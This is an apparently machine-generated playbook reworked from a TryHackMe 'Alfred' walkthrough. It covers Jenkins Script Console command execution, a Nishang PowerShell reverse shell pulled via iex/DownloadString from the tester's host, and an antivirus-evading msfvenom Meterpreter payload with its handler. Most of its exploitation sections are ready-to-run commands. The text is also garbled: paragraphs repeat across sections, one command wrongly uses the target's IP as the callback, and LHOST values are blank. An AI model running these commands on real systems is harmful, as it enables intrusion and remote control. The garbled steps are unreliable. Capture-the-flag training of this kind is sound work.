# Alfred - TryHackMe writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B7F9E5B826FF33B`
> Repository: Esther7171/TryHackMe-Walkthroughs
> Original path: Room/Alfred/readme.md
> Source: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Alfred/readme.md
> License: BSD
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The Nmap scan reveals three open ports: Port 80 – HTTP service (Microsoft IIS 7.5) Port 3389 – RDP (likely not useful at this point) Port 8080 – Running Jetty server (possibly hosting Jenkins)

## Concept

The Nmap scan reveals three open ports: Port 80 – HTTP service (Microsoft IIS 7.5) Port 3389 – RDP (likely not useful at this point) Port 8080 – Running Jetty server (possibly hosting Jenkins)

## Objective

Reproduce the documented solution for Alfred - TryHackMe writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1: Reconnaissance
- Step 2: Exploitation
- Preparing the Reverse Shell
- Preparing the Reverse Shell (command 2)

## Tools

nmap, netcat, python, file, git

## Phases

### recon: Step 1: Reconnaissance

The Nmap scan reveals three open ports: Port 80 – HTTP service (Microsoft IIS 7.5) Port 3389 – RDP (likely not useful at this point) Port 8080 – Running Jetty server (possibly hosting Jenkins)

**Expected:** :~$ nmap -sV {target_ip}
Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-04 20:35 IST
Nmap scan report for {target_ip}
Host is up (0.19s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT     STATE SERVICE            VERSION
80/tcp   open  http               Microsoft IIS httpd 7.5
3389/tcp open  ssl/ms-wbt-server?
8080/tcp open  http               Jetty 9.4.z-SNAPSHOT
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

### exploitation: Step 2: Exploitation

While scrolling through the Jenkins interface, I finally found something promising under Manage Jenkins → Script Console. After experimenting for a bit, I figured out how to run commands. Let’s test it by listing the contents of the C: drive using: Nice! We got some output. Now let’s move on to getting a reverse shell.

Documented artifact:
cmd = "cmd.exe /c dir"
println cmd.execute().text

**Expected:** output.

### exploitation: Preparing the Reverse Shell

We'll use Nishang, a collection of PowerShell scripts for exploitation. Clone the repo: Navigate to the Shells directory: Now, we’ll host the reverse shell script using a simple Python HTTP server: Meanwhile, set up a Netcat listener on a different port to catch the shell:

```bash
git clone https://github.com/samratashok/nishang
```

### exploitation: Preparing the Reverse Shell (command 2)

We'll use Nishang, a collection of PowerShell scripts for exploitation. Clone the repo: Navigate to the Shells directory: Now, we’ll host the reverse shell script using a simple Python HTTP server: Meanwhile, set up a Netcat listener on a different port to catch the shell:

```bash
cd nishang/Shells/
```

### exploitation: Preparing the Reverse Shell (command 3)

We'll use Nishang, a collection of PowerShell scripts for exploitation. Clone the repo: Navigate to the Shells directory: Now, we’ll host the reverse shell script using a simple Python HTTP server: Meanwhile, set up a Netcat listener on a different port to catch the shell:

```bash
python3 -m http.server
```

### exploitation: Executing the Reverse Shell

We’ll download and execute the reverse shell script on the target machine via the Jenkins Script Console: Example with my setup: And... boom! Got the reverse shell back:

Documented artifact:
cmd = "powershell iex (New-Object Net.WebClient).DownloadString('http://your-ip:your-port/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress your-ip -Port your-port"
println cmd.execute()

### exploitation: Executing the Reverse Shell (command 2)

We’ll download and execute the reverse shell script on the target machine via the Jenkins Script Console: Example with my setup: And... boom! Got the reverse shell back:

Documented artifact:
cmd = "powershell iex (New-Object Net.WebClient).DownloadString('http://{target_ip}:8000/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress {target_ip} -Port 1234"
println cmd.execute()

### flag_recovery: User Flag.txt

We begin by retrieving the user.txt file from the compromised system:

```bash
cat 'C:\Users\bruce\Desktop\user.txt'
```

### analysis: Switching to Meterpreter

To make privilege escalation easier and more efficient, let’s upgrade to a Meterpreter shell using a custom payload. Generate the payload with msfvenom: This payload uses the x86/shikata_ga_nai encoder to help evade antivirus detection.

```bash
msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST= LPORT= -f exe -o shell-test.exe
```

### analysis: Setting Up the Handler

Start Metasploit Framework Console: Configure the handler:

```bash
msfconsole -q
```

### analysis: Setting Up the Handler (command 2)

Start Metasploit Framework Console: Configure the handler:

```bash
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 
set LPORT 5555
run
```

### analysis: Delivering the Payload

Now, we need to transfer the shell-test.exe file to the target. From the directory where your payload is saved (e.g., /home/user), run a simple Python server: On the target (via the reverse shell), download the file: Execute the payload: Once the Meterpreter shell is received, type:

```bash
python3 -m http.server
```

## Source

- Repository: `Esther7171/TryHackMe-Walkthroughs`
- Path: `Room/Alfred/readme.md`
- Commit: `138c0c2c34de41237df1170ed20b355e15193173`
- URL: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Alfred/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
